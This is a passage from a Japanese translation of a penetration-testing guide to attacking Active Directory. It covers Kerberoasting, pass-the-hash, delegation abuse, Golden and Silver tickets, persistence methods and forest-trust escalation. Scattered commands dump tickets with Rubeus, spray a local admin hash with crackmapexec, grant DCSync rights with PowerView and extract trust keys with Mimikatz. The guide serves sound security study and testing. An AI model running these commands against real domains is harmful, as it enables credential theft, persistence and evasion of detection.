コンピューター主体が、他のコンピューターオブジェクトやグループに対する外向きの制御権を持つ場合もあります。取得後は、ネストされたメンバーシップと有効なACLをそれぞれ確認してください。別のコンピューターオブジェクトへの書き込み権限によってアカウントを変更できる場合があり、グループメンバーシップに関する権限がログオン権限につながることもあります。ステージング済みアカウントのフラグ、予測可能な命名規則、または`GenericWrite`エッジだけでは、攻撃経路全体が成立する証明にはなりません。

ファイル、共有、またはバックアップ内に `msDS-ManagedPassword` blob の読み取り可能なコピーがある場合、それは別の情報露出経路となります。LDAP の読み取り ACL では、別の場所に保存されたコピーを保護できません。解釈する前に、データが管理パスワード blob であることを確認し、認可された LDAP 読み取りや KDS ルートキーの導出とは区別してください。

### Kerberoast

Kerberoasting とは、ユーザーアカウントに紐付いたサービスが使用する **TGS チケット**を取得し、ユーザーのパスワードに基づく暗号化を**オフライン**で解読する手法です。

詳しくはこちら：


{{#ref}}
kerberoast.md
{{#endref}}

### <span class="translation-source-anchor" id="remote-connection-rdp-ssh-ftp-win-rm-etc"></span>リモート接続（RDP、SSH、FTP、Win-RM など）

認証情報を入手したら、**マシン**にアクセスできるか確認しましょう。その際、ポートスキャンの結果に応じて、**CrackMapExec** を使い、複数のサーバーへのさまざまなプロトコルでの接続を試すことができます。

### <span class="translation-source-anchor" id="local-privilege-escalation"></span>ローカル権限昇格

認証情報を侵害した場合、または一般的なドメインユーザーとしてセッションを確立し、**ドメイン内の任意のマシン**にアクセスできる場合は、**ローカルでの権限昇格と認証情報の収集**につながる経路を探しましょう。ローカル管理者権限があれば、メモリ（LSASS）やローカルストレージ（SAM）から**他のユーザーのハッシュをダンプ**できる場合があります。

この本には、[**Windows のローカル権限昇格**](../windows-local-privilege-escalation/index.html)と[**チェックリスト**](../checklist-windows-privilege-escalation.md)について詳しく説明したページがあります。また、[**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite)の使用もお忘れなく。

### <span class="translation-source-anchor" id="current-session-tickets"></span>現在のセッションのチケット

現在のユーザーに、予期しないリソースへの**アクセス権を与える** **チケット**が見つかる可能性は**低い**ですが、次の方法で確認できます。

```bash
## List all tickets (if not admin, only current user tickets)
.\Rubeus.exe triage
## Dump the interesting one by luid
.\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
[IO.File]::WriteAllBytes("ticket.kirbi", [Convert]::FromBase64String("<BASE64_TICKET>"))
```

### <span class="translation-source-anchor" id="ntlm-relay-1"></span>NTLM リレー

ドメインの認証情報またはユーザーセッションを使っている場合は、NTLM の[**リレー攻撃**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack)を再検討しましょう。認証済みの列挙や強制認証の手法を使うと、未認証の偵察では利用できなかったリレー経路が明らかになることがあります。

### <span class="translation-source-anchor" id="コンピューター共有--smb-共有内の認証情報を探す"></span><span class="translation-source-anchor" id="looks-for-creds-in-computer-shares--smb-shares"></span>コンピューターの共有 | SMB 共有から認証情報を探す

基本的な認証情報を入手したら、AD 内で共有されている**興味深いファイルを** **見つけられる**か確認しましょう。手作業でも可能ですが、非常に退屈で反復的な作業です（確認が必要な文書が何百件も見つかった場合はなおさらです）。

[**使用できるツールについては、こちらをご覧ください。**](../../network-services-pentesting/pentesting-smb/index.html#domain-shared-folders-search)

### <span class="translation-source-anchor" id="ntlm-認証情報を窃取する"></span><span class="translation-source-anchor" id="steal-ntlm-creds-1"></span>NTLM 認証情報の窃取

他の PC や共有に**アクセス**できる場合は、（SCF ファイルなどの）**ファイルを配置**できます。何らかの形でそのファイルが開かれると、**あなたに対する NTLM 認証を誘発**し、**NTLM チャレンジ**を**盗み**取って解読できる場合があります。


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="cve-2021-1675cve-2021-34527-printnightmare"></span>CVE-2021-1675/CVE-2021-34527 プリントナイトメア

この脆弱性により、認証済みのユーザーなら誰でも**ドメインコントローラーを侵害**できました。


{{#ref}}
printnightmare.md
{{#endref}}

## <span class="translation-source-anchor" id="特権のある認証情報セッションを使った-active-directory-の権限昇格"></span><span class="translation-source-anchor" id="privilege-escalation-on-active-directory-with-privileged-credentialssession"></span>特権認証情報／セッションを使った Active Directory の権限昇格

**以下の手法では、通常のドメインユーザー権限だけでは不十分で、攻撃を実行するには特別な権限または認証情報が必要です。**

### <span class="translation-source-anchor" id="hash-extraction"></span>ハッシュの抽出

[AsRepRoast](asreproast.md)、[パスワードスプレー](password-spraying.md)、[Kerberoast](kerberoast.md)を使って、**ローカル管理者アカウントを侵害**できていることを願います。中継攻撃も含む[Responder](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md)、[EvilSSDP](../../generic-methodologies-and-resources/pentesting-network/spoofing-ssdp-and-upnp-devices.md)、[ローカルでの権限昇格](../windows-local-privilege-escalation/index.html)を行っていることでしょう。\
それから、メモリ内とローカルにあるすべてのハッシュをダンプする時間です。\
[**ハッシュを取得するさまざまな方法については、このページをお読みください。**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

### <span class="translation-source-anchor" id="pass-the-hash"></span>パス・ザ・ハッシュ

**ユーザーのハッシュを入手したら**、それを使ってユーザーに**なりすます**ことができます。\
その**ハッシュ**を使って**NTLM認証を実行**する**ツール**を使う必要があります。そのツールは認証を**実行**します。**または**新しい**sessionlogon**を作成して、その**ハッシュ**を**LSASS**に**注入**することもできます。そうすると、**NTLM認証が実行される**たびに、その**ハッシュが使用されます。** 後者の方法はmimikatzが実行するものです。\
[**詳しくはこのページをご覧ください。**](../ntlm/index.html#pass-the-hash)

### Over Pass the Hash／Pass the Key

この攻撃では、一般的なNTLMプロトコルを使ったPass the Hashの代わりに、**ユーザーのNTLMハッシュを使ってKerberosチケットを要求**します。そのため、NTLMプロトコルが無効化され、認証プロトコルとして**Kerberosのみが許可**されているネットワークで特に**有用**です。


{{#ref}}
over-pass-the-hash-pass-the-key.md
{{#endref}}

### <span class="translation-source-anchor" id="pass-the-ticket"></span>チケットを渡す

**Pass The Ticket（PTT）** 攻撃では、攻撃者はパスワードやハッシュ値の代わりに、**ユーザーの認証チケットを盗みます**。盗んだチケットを使って**ユーザーになりすまし**、ネットワーク内のリソースやサービスへ不正にアクセスします。


{{#ref}}
pass-the-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="credentials-reuse"></span>認証情報の再利用

ローカル**管理者**の**ハッシュ**または**パスワード**を持っている場合は、それを使って他の**PC**に**ローカルログイン**できるか試してください。

```bash
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

> [!WARNING]
> これはかなり**目立つ**ことに注意してください。また、**LAPS**によって**防止**できます。

### <span class="translation-source-anchor" id="mssql-abuse--trusted-links"></span>MSSQLの悪用と信頼されたリンク

ユーザーが**MSSQLインスタンスへのアクセス**権限を持っている場合、それを使ってMSSQLホスト上で（SAとして実行されていれば）**コマンドを実行**したり、NetNTLM**ハッシュ**を**窃取**したり、**中継** **攻撃**を実行したりできる可能性があります。\
別のインスタンスからデータベースリンクを通じてMSSQLインスタンスが信頼されている場合、リンク先データベースに対する権限を持つユーザーは、信頼関係を**利用してもう一方のインスタンスでクエリを実行**できる可能性があります。こうした信頼関係は連鎖することがあり、最終的に設定ミスのあるデータベースに到達すると、ユーザーがコマンドを実行できる場合があります。\
**データベース間のリンクは、フォレストの信頼関係をまたいでも機能します。**


{{#ref}}
abusing-ad-mssql.md
{{#endref}}

### <span class="translation-source-anchor" id="it-assetdeployment-platforms-abuse"></span>IT資産管理／デプロイメントプラットフォームの悪用

サードパーティ製のインベントリおよびデプロイメントスイートは、認証情報やコード実行につながる強力な経路を提供していることがよくあります。以下を参照してください。

{{#ref}}
sccm-management-point-relay-sql-policy-secrets.md
{{#endref}}

{{#ref}}
lansweeper-security.md
{{#endref}}

### <span class="translation-source-anchor" id="unconstrained-delegation"></span>制約のない委任

属性[ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>)を持つコンピューターオブジェクトが見つかり、そのコンピューターに対するドメイン権限がある場合、そのコンピューターにログインしたすべてのユーザーのメモリからTGTをダンプできます。\
そのため、**ドメイン管理者がそのコンピューターにログインすると**、その管理者のTGTをダンプし、[Pass the Ticket](pass-the-ticket.md)を使ってその管理者になりすますことができます。\
制約付き委任を利用すれば、**プリントサーバーを自動的に侵害**することさえ可能です（できればDCであるとよいでしょう）。


{{#ref}}
unconstrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="constrained-delegation"></span>制約付き委任

ユーザーまたはコンピューターに「制約付き委任」が許可されている場合、**コンピューター上の特定のサービスにアクセスするため、任意のユーザーになりすます**ことができます。\
したがって、このユーザーまたはコンピューターの**ハッシュを侵害**すれば、**任意のユーザー**（ドメイン管理者を含む）になりすまして、特定のサービスにアクセスできます。


{{#ref}}
constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="resource-based-constrained-delegation"></span><span class="translation-source-anchor" id="resourced-based-constrain-delegation"></span>リソースベースの制約付き委任

リモートコンピューターのActive Directoryオブジェクトに対する**WRITE**権限があれば、**高い権限**でコードを実行できるようになります。


{{#ref}}
resource-based-constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="permissionsacls-abuse"></span>権限／ACLの悪用

侵害したユーザーが、ドメイン内のオブジェクトに対して**有用な権限を持っている**場合があり、それを利用して横方向に**移動**したり、権限を**昇格**したりできます。


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="printer-spoolerサービスの悪用"></span><span class="translation-source-anchor" id="printer-spooler-service-abuse"></span>プリンター スプーラー サービスの悪用

ドメイン内で**待ち受け中のスプーラーサービス**を発見すると、これを**悪用**して**新たな認証情報を取得**し、**権限を昇格**できる場合があります。


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="サードパーティのセッションの悪用"></span><span class="translation-source-anchor" id="third-party-sessions-abuse"></span>サードパーティーのセッションの悪用

**他のユーザー**が**侵害された**マシンに**アクセス**すると、**メモリから認証情報を収集**したり、**そのユーザーのプロセスにビーコンを注入**してなりすましたりできます。\
通常、ユーザーはRDP経由でシステムにアクセスします。そこで、他のユーザーのRDPセッションに対して実行できる攻撃をいくつか紹介します。


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### LAPS

**LAPS**は、ドメインに参加しているコンピューターの**ローカル管理者パスワード**を管理する仕組みです。パスワードが**ランダム化**され、各コンピューターで一意となり、頻繁に**変更**されるようにします。これらのパスワードはActive Directoryに保存され、承認されたユーザーのみがアクセスできるよう、ACLで制御されます。これらのパスワードにアクセスするための十分な権限があれば、他のコンピューターへピボットできます。


{{#ref}}
laps.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-theft"></span>証明書の窃取

証明書の窃取やテンプレートの悪用に取り組む前に、AD CSの登録、証明書マッピング、列挙については[AD証明書の概要](ad-certificates.md)を参照してください。

侵害したマシンから**証明書を収集**することで、環境内の権限を昇格できる場合があります。


{{#ref}}
ad-certificates/certificate-theft.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-templates-abuse"></span>証明書テンプレートの悪用

**脆弱なテンプレート**が構成されている場合、それを悪用して権限を昇格できることがあります。


{{#ref}}
ad-certificates/domain-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="高権限アカウントでのポストエクスプロイテーション"></span><span class="translation-source-anchor" id="post-exploitation-with-high-privilege-account"></span>高い権限を持つアカウントによる侵害後の活動

### <span class="translation-source-anchor" id="dumping-domain-credentials"></span>ドメイン認証情報のダンプ

**ドメイン管理者**、あるいはさらに望ましい**エンタープライズ管理者**の権限を取得したら、**ダンプ**して**ドメインデータベース**、_ntds.dit_ を取得できます。

[**DCSync攻撃の詳細はこちら**](dcsync.md)。

[**NTDS.ditの窃取方法の詳細はこちら**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

`ntds.dit`と`SYSTEM`ハイブを含む、読み取り可能なバックアップアーカイブは、展開する前であっても、ディレクトリの機密データが露出したものとして扱う必要があります。古いパスワードハッシュがあっても、他のオブジェクト属性が安全だとは限りません。`description`などのフィールドに、認証情報や運用上のメモが含まれていることがあります。まずアーカイブ内のメンバー名を確認し、展開したデータベースの内容が通常の列挙結果に含まれないようにしてください。

### <span class="translation-source-anchor" id="永続化のためのprivesc"></span><span class="translation-source-anchor" id="privesc-as-persistence"></span>権限昇格を永続化に利用する

前述の手法の一部は、永続化にも利用できます。\
たとえば、次のようなことができます。

- ユーザーを[**Kerberoast**](kerberoast.md)攻撃に脆弱な状態にする

  ```bash
  Set-DomainObject -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}r
  ```

- ユーザーを[**ASREPRoast**](asreproast.md)攻撃に脆弱な状態にする

  ```bash
  Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
  ```

- ユーザーに[**DCSync**](#dcsync)権限を付与する

  ```bash
  Add-DomainObjectAcl -TargetIdentity "DC=SUB,DC=DOMAIN,DC=LOCAL" -PrincipalIdentity bfarmer -Rights DCSync
  ```

### Silver Ticket

**Silver Ticket攻撃**では、**NTLMハッシュ**（たとえば**コンピューターアカウントのハッシュ**）を使って、特定のサービス用の**正規のサービスチケット（TGS）** を作成します。この手法は**サービスの権限にアクセスする**ために使用されます。


{{#ref}}
silver-ticket.md
{{#endref}}

### Golden Ticket

**Golden Ticket攻撃**では、攻撃者がActive Directory（AD）環境の**krbtgtアカウントのNTLMハッシュ**を取得します。このアカウントは、ADネットワーク内での認証に不可欠なすべての**チケット認可チケット（TGT）** への署名に使われるため、特別なアカウントです。

このハッシュを取得すると、攻撃者は任意のアカウントの**TGT**を作成できます（Silver Ticket攻撃）。


{{#ref}}
golden-ticket.md
{{#endref}}

### Diamond Ticket

これは、**一般的なGolden Ticketの検知メカニズムを回避する**方法で偽造されたGolden Ticketのようなものです。


{{#ref}}
diamond-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-account-persistence"></span>**証明書を利用したアカウントの永続化**

**アカウントの証明書を所持している、または証明書を要求できる**ことは、ユーザーがパスワードを変更した後も、そのアカウントへのアクセスを維持する非常に有効な方法です。


{{#ref}}
ad-certificates/account-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-domain-persistence"></span>**証明書を利用したドメインの永続化**

**証明書を使って、ドメイン内で高い権限を永続化することもできます。**


{{#ref}}
ad-certificates/domain-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="adminsdholder-group"></span>AdminSDHolder グループ

Active Directory の **AdminSDHolder** オブジェクトは、標準の **アクセス制御リスト（ACL）** をこれらのグループに適用することで、Domain Admins や Enterprise Admins などの**特権グループ**を保護し、不正な変更を防ぎます。しかし、この機能は悪用される可能性があります。攻撃者が AdminSDHolder の ACL を変更して一般ユーザーにフルアクセス権を与えると、そのユーザーはすべての特権グループを広範に制御できるようになります。保護を目的としたこのセキュリティ対策も、注意深く監視しなければ、かえって不当なアクセスを許してしまう可能性があります。

[**AdminDSHolder グループの詳細はこちら。**](privileged-groups-and-token-privileges.md#adminsdholder-group)

### <span class="translation-source-anchor" id="dsrm-credentials"></span>DSRM 資格情報

すべての**ドメインコントローラー（DC）** には、**ローカル管理者**アカウントが存在します。このようなマシンで管理者権限を取得すると、**mimikatz**を使ってローカル Administrator のハッシュを抽出できます。その後、このパスワードを**使用可能にする**ためにレジストリを変更する必要があります。これにより、ローカル Administrator アカウントへのリモートアクセスが可能になります。


{{#ref}}
dsrm-credentials.md
{{#endref}}

### <span class="translation-source-anchor" id="acl-persistence"></span>ACL による永続化

特定のドメインオブジェクトに対する**ユーザー**の**特別なアクセス許可**を**付与**しておけば、将来そのユーザーが**権限を昇格**できるようになります。


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="security-descriptors"></span>セキュリティ記述子

**セキュリティ記述子**は、ある**オブジェクト**が別の**オブジェクト** **に対して**持つ**アクセス許可**を**格納**するために使用されます。オブジェクトの**セキュリティ記述子**に**わずかな変更**を**加える**だけで、特権グループのメンバーでなくても、そのオブジェクトに対する非常に強力な権限を取得できます。


{{#ref}}
security-descriptors.md
{{#endref}}

### <span class="translation-source-anchor" id="dynamic-objects-anti-forensics--evasion"></span>動的オブジェクトを使ったフォレンジック対策／回避

`dynamicObject`補助クラスを悪用して、`entryTTL`/`msDS-Entry-Time-To-Die`を設定した、存続期間の短いプリンシパル／GPO／DNSレコードを作成します。これらはトゥームストーンを残さずに自動削除され、LDAP の証拠を消去する一方で、孤立した SID、壊れた`gPLink`参照、またはキャッシュされた DNS 応答（例：AdminSDHolder の ACE 汚染や、悪意のある`gPCFileSysPath`／AD 統合 DNS リダイレクト）を残します。

{{#ref}}
ad-dynamic-objects-anti-forensics.md
{{#endref}}

### Skeleton Key

メモリ内の**LSASS**を改変して**共通パスワード**を設定し、すべてのドメインアカウントへのアクセスを可能にします。


{{#ref}}
skeleton-key.md
{{#endref}}

### <span class="translation-source-anchor" id="custom-ssp"></span>カスタム SSP

[SSP（Security Support Provider）とは何か、こちらをご覧ください。](../authentication-credentials-uac-and-efs/index.html#security-support-provider-interface-sspi)\
独自の**SSP**を作成して、**捕捉**するために **平文**の**資格情報**を取得できます。


{{#ref}}
custom-ssp.md
{{#endref}}

### DCShadow

ADに**新しいドメイン コントローラー**を登録し、それを使って、指定したオブジェクトの**属性を変更**（SIDHistory、SPN など）します。変更に関する**ログ**を一切**残さず**に**変更**できます。**DA**権限が必要で、**ルート ドメイン**内にいる必要があります。\
誤ったデータを使うと、かなり厄介なログが残るので注意してください。


{{#ref}}
dcshadow.md
{{#endref}}

### <span class="translation-source-anchor" id="laps-persistence"></span>LAPS による永続化

これまで、**LAPS パスワードを読み取るのに十分な権限**がある場合に、権限を昇格する方法について説明しました。しかし、これらのパスワードは**永続化の維持**にも利用できます。\
確認してください：


{{#ref}}
laps.md
{{#endref}}

## <span class="translation-source-anchor" id="forest-の権限昇格---domain-trusts"></span><span class="translation-source-anchor" id="forest-privilege-escalation---domain-trusts"></span>フォレストでの権限昇格 - ドメイン信頼関係

Microsoft はセキュリティ境界として**フォレスト**を捉えています。つまり、**単一のドメインが侵害されると、フォレスト全体が侵害される可能性がある**ということです。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="basic-information"></span>基本情報

[**ドメイン信頼関係**](<http://technet.microsoft.com/en-us/library/cc759554(v=ws.10).aspx>)とは、ある**ドメイン**のユーザーが別の**ドメイン**のリソースにアクセスできるようにするセキュリティ機構です。これは、2つのドメインの認証システム間に実質的な接続を作り、認証の検証をシームレスに行えるようにします。ドメイン間で信頼関係を設定すると、信頼関係の整合性を保つために重要な特定の**キー**を、両者の**ドメイン コントローラー（DC）** 間で交換し、保持します。

一般的なシナリオでは、ユーザーが**信頼されているドメイン**内のサービスにアクセスする場合、まず自分のドメインの DC に、**インター レルム TGT**と呼ばれる特別なチケットを要求する必要があります。この TGT は、両方のドメインが合意した共有**キー**で暗号化されています。次にユーザーは、この TGT を**信頼されているドメインの DC**に提示し、サービス チケット（**TGS**）を取得します。信頼されているドメインの DC がインター レルム TGT の検証に成功すると、TGS を発行し、ユーザーにサービスへのアクセスを許可します。

**手順**：

1. **ドメイン 1**内の**クライアント コンピューター**は、**NTLM ハッシュ**を使って**ドメイン コントローラー（DC1）** に**チケット保証チケット（TGT）** を要求し、プロセスを開始します。
2. クライアントの認証に成功すると、DC1 は新しい TGT を発行します。
3. 次にクライアントは、**ドメイン 2**のリソースへのアクセスに必要な**インター レルム TGT**を DC1 に要求します。
4. インター レルム TGT は、双方向のドメイン信頼関係の一環として、DC1 と DC2 の間で共有される**信頼キー**で暗号化されています。
5. クライアントはインター レルム TGT を**ドメイン 2 のドメイン コントローラー（DC2）** に持っていきます。
6. DC2 は共有信頼キーを使ってインター レルム TGT を検証し、有効であれば、クライアントがアクセスしようとしているドメイン 2 のサーバー用に**チケット保証サービス（TGS）** を発行します。
7. 最後に、クライアントはこの TGS をサーバーに提示して、ドメイン 2 のサービスへのアクセスを取得します。TGS はサーバーのアカウント ハッシュで暗号化されています。

### <span class="translation-source-anchor" id="trust-の種類"></span><span class="translation-source-anchor" id="different-trusts"></span>さまざまな信頼関係

**信頼関係は一方向または双方向に設定できる**点に注意することが重要です。2方向のオプションでは、両方のドメインが互いに信頼します。一方、**1方向**の信頼関係では、一方のドメインが**信頼される**ドメイン、もう一方が**信頼する**ドメインになります。後者の場合、**信頼される側のドメインから、信頼する側のドメイン内のリソースにのみアクセスできます**。

Domain AがDomain Bを信頼する場合、Aが信頼する側のドメインで、Bが信頼される側のドメインです。さらに、**Domain A**では**送信方向の信頼**となり、**Domain B**では**受信方向の信頼**となります。

**さまざまな信頼関係**

- **親子信頼**：同一フォレスト内でよく見られる構成で、子ドメインは親ドメインとの双方向の推移的信頼関係を自動的に持ちます。つまり、親ドメインと子ドメインの間で認証要求をシームレスにやり取りできます。
- **クロスリンク信頼**：「ショートカット信頼」とも呼ばれ、紹介処理を迅速化するために子ドメイン間で確立されます。複雑なフォレストでは、通常、認証の紹介はフォレストのルートまで上がってから、対象ドメインへ下りていく必要があります。クロスリンクを作成するとこの経路が短縮されるため、地理的に分散した環境では特に有効です。
- **外部信頼**：互いに関連のない異なるドメイン間に設定され、性質上、非推移的です。[Microsoftのドキュメント](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>)によると、外部信頼は、フォレスト信頼で接続されていない現在のフォレスト外のドメインにあるリソースへアクセスする場合に役立ちます。外部信頼では、SIDフィルタリングによってセキュリティが強化されます。
- **ツリールート信頼**：フォレストのルートドメインと、新たに追加されたツリールートとの間で自動的に確立されます。あまり一般的ではありませんが、ツリールート信頼はフォレストに新しいドメインツリーを追加する際に重要です。これにより、新しいツリーは固有のドメイン名を維持でき、双方向の推移性が確保されます。詳しくは[Microsoftのガイド](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>)をご覧ください。
- **フォレスト信頼**：2つのフォレストルートドメイン間の双方向の推移的信頼関係で、セキュリティ対策を強化するためにSIDフィルタリングも適用されます。
- **MIT信頼**：Windows以外の[RFC4120準拠](https://tools.ietf.org/html/rfc4120)のKerberosドメインとの間で確立されます。MIT信頼はやや特殊で、Windowsエコシステム外のKerberosベースのシステムとの統合が必要な環境に適しています。

#### <span class="translation-source-anchor" id="trust-関係におけるその他の違い"></span><span class="translation-source-anchor" id="other-differences-in-trusting-relationships"></span>**信頼関係**におけるその他の違い

- 信頼関係は**推移的**（AがBを信頼し、BがCを信頼する場合、AはCを信頼する）にも、**非推移的**にも設定できます。
- 信頼関係は、**双方向の信頼**（双方が互いを信頼する）にも、**一方向の信頼**（一方だけが他方を信頼する）にも設定できます。

### <span class="translation-source-anchor" id="attack-path"></span>攻撃経路

1. 信頼関係を**列挙**する
2. **セキュリティプリンシパル**（ユーザー／グループ／コンピューター）が、**もう一方のドメイン**のリソースへの**アクセス権**を持っていないか確認します。たとえば、ACEエントリや、もう一方のドメインのグループに所属しているかどうかを確認します。**ドメイン間の関係**も探します（おそらく、そのために信頼関係が作成されています）。
   1. この場合、Kerberoastも別の選択肢となる可能性があります。
3. ドメイン間を**横断**できる**アカウント**を**侵害**する。

攻撃者が別のドメインのリソースにアクセスするには、主に次の3つの方法があります。

- **ローカルグループのメンバーシップ**：プリンシパルは、サーバー上の「Administrators」グループなど、マシンのローカルグループに追加され、そのマシンに対する大きな権限を与えられることがあります。
- **外部ドメインのグループメンバーシップ**：プリンシパルは、外部ドメイン内のグループのメンバーになることもできます。ただし、この方法の有効性は、信頼関係の種類とグループのスコープによって異なります。
- **アクセス制御リスト（ACL）**：プリンシパルは**ACL**、特に**DACL**内の**ACE**のエンティティとして指定され、特定のリソースへのアクセス権を付与されることがあります。ACL、DACL、ACEの仕組みをさらに詳しく知りたい場合は、「[An ACE Up The Sleeve](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)」というホワイトペーパーが非常に参考になります。<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="権限を持つ外部ユーザーgroup-の検索"></span><span class="translation-source-anchor" id="find-external-usersgroups-with-permissions"></span>アクセス許可を持つ外部ユーザー／グループを見つける

**`CN=<user_SID>,CN=ForeignSecurityPrincipals,DC=domain,DC=com`** を確認すると、ドメイン内の外部セキュリティプリンシパルを見つけられます。これらは**外部ドメイン／フォレスト**のユーザーまたはグループです。

これは**Bloodhound**またはPowerViewを使って確認できます。

```powershell
# Get users that are i groups outside of the current domain
Get-DomainForeignUser

# Get groups inside a domain with users our
Get-DomainForeignGroupMember
```

### <span class="translation-source-anchor" id="child-to-parent-forest-privilege-escalation"></span>子ドメインから親フォレストへの権限昇格

```bash
# From PowerView
Get-DomainTrust

SourceName      : sub.domain.local    --> current domain
TargetName      : domain.local        --> foreign domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : WITHIN_FOREST       --> WITHIN_FOREST: Both in the same forest
TrustDirection  : Bidirectional       --> Trust direction (2ways in this case)
WhenCreated     : 2/19/2021 1:28:00 PM
WhenChanged     : 2/19/2021 1:28:00 PM
```

ドメインの信頼関係を列挙するその他の方法：

```bash
# Get DCs
nltest /dsgetdc:<DOMAIN>

# Get all domain trusts
nltest /domain_trusts /all_trusts /v

# Get all trust of a domain
nltest /dclist:sub.domain.local
nltest /server:dc.sub.domain.local /domain_trusts /all_trusts
```

> [!WARNING]
> 信頼キーは**2つ**あり、1つは _子ドメイン --> 親ドメイン_ 用、もう1つは _親ドメイン_ --> _子ドメイン_ 用です。\
> 現在のドメインで使用されているキーは、次の方法で確認できます。
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
> Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\mcorp$"'
> ```

#### <span class="translation-source-anchor" id="sid-history-injection"></span>SID履歴のインジェクション

SID履歴のインジェクションを利用して信頼関係を悪用し、エンタープライズ管理者として子／親ドメインへ権限昇格します。


{{#ref}}
sid-history-injection.md
{{#endref}}

#### <span class="translation-source-anchor" id="exploit-writeable-configuration-nc"></span>書き込み可能なConfiguration NCを悪用する

Configuration Naming Context（NC）をどのように悪用できるかを理解することは重要です。Configuration NCは、Active Directory（AD）環境のフォレスト全体にわたる構成データの中央リポジトリとして機能します。このデータはフォレスト内のすべてのドメインコントローラー（DC）に複製され、書き込み可能なDCはConfiguration NCの書き込み可能なコピーを保持します。これを悪用するには、**DC上でSYSTEM権限**を持っている必要があります。子DCが望ましいです。

**GPOをルートDCサイトにリンクする**

Configuration NCのSitesコンテナーには、ADフォレスト内のドメイン参加コンピューターのサイトに関する情報が含まれています。攻撃者は、任意のDCでSYSTEM権限を使って、GPOをルートDCのサイトにリンクできます。この操作により、これらのサイトに適用されるポリシーを操作し、ルートドメインを侵害できる可能性があります。

詳しくは、[SIDフィルタリングの回避](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)に関する研究を参照してください。<sup>[[12]](#references)</sup>

**フォレスト内の任意のgMSAを侵害する**

攻撃経路の1つは、ドメイン内の特権を持つgMSAを標的にすることです。gMSAのパスワード計算に不可欠なKDSルートキーは、Configuration NCに保存されています。任意のDCでSYSTEM権限があれば、KDSルートキーにアクセスし、フォレスト内の任意のgMSAのパスワードを計算できます。

詳細な分析と手順ごとのガイダンスは、以下をご覧ください。


{{#ref}}
golden-dmsa-gmsa.md
{{#endref}}

補完的な委任 MSA 攻撃（BadSuccessor – 移行属性の悪用）：


{{#ref}}
badsuccessor-dmsa-migration-abuse.md
{{#endref}}

外部の追加調査：[Golden gMSA Trust Attacks](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5)。<sup>[[13]](#references)</sup>

**スキーマ変更攻撃**

この手法では、新しい特権 AD オブジェクトが作成されるまで待つ必要があるため、忍耐が求められます。SYSTEM 権限があれば、攻撃者は AD スキーマを変更して、任意のユーザーにすべてのクラスに対する完全な制御権を付与できます。これにより、新たに作成された AD オブジェクトへの不正アクセスや制御につながる可能性があります。

詳しくは、[Schema Change Trust Attacks](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6)をご覧ください。<sup>[[14]](#references)</sup>

**ADCS ESC5 による DA から EA への昇格**

ADCS ESC5 の脆弱性は、公開鍵基盤（PKI）オブジェクトの制御を悪用して、フォレスト内の任意のユーザーとして認証できる証明書テンプレートを作成します。PKI オブジェクトは Configuration NC に存在するため、書き込み可能な子 DC が侵害されると、ESC5 攻撃を実行できます。

詳しくは、[From DA to EA with ESC5](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/)をご覧ください。<sup>[[15]](#references)</sup>ADCS がない場合、攻撃者は必要なコンポーネントをセットアップできます。詳しくは、[Escalating from Child Domain Admins to Enterprise Admins](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/)をご覧ください。<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="external-forest-domain---one-way-inbound-or-bidirectional"></span>外部フォレストドメイン - 一方向（インバウンド）または双方向

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM
```

